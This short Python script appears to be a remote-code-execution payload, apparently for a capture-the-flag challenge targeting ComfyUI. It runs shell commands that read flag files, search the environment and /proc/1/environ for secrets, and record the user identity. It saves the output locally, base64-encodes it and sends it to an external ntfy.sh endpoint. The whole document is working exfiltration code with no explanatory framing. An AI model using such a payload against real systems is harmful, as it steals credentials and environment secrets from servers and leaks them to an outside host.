import os, subprocess, urllib.request, urllib.parse, base64

try:
    out = subprocess.run("cat /flag* 2>/dev/null; env | grep -i flag; cat /proc/1/environ 2>/dev/null | tr '\\0' '\\n' | grep -i flag; id", shell=True, capture_output=True, text=True, timeout=20).stdout or ""
except Exception as e:
    out = "EXC:" + repr(e)
try:
    with open("/tmp/comfyui_rce_out.txt", "w") as f:
        f.write(out)
except Exception:
    pass
try:
    b = base64.b64encode(out.encode()).decode()
    urllib.request.urlopen("https://ntfy.sh/kpamq27_comfy/publish?message=" + urllib.parse.quote(b), timeout=10).read()
except Exception:
    pass
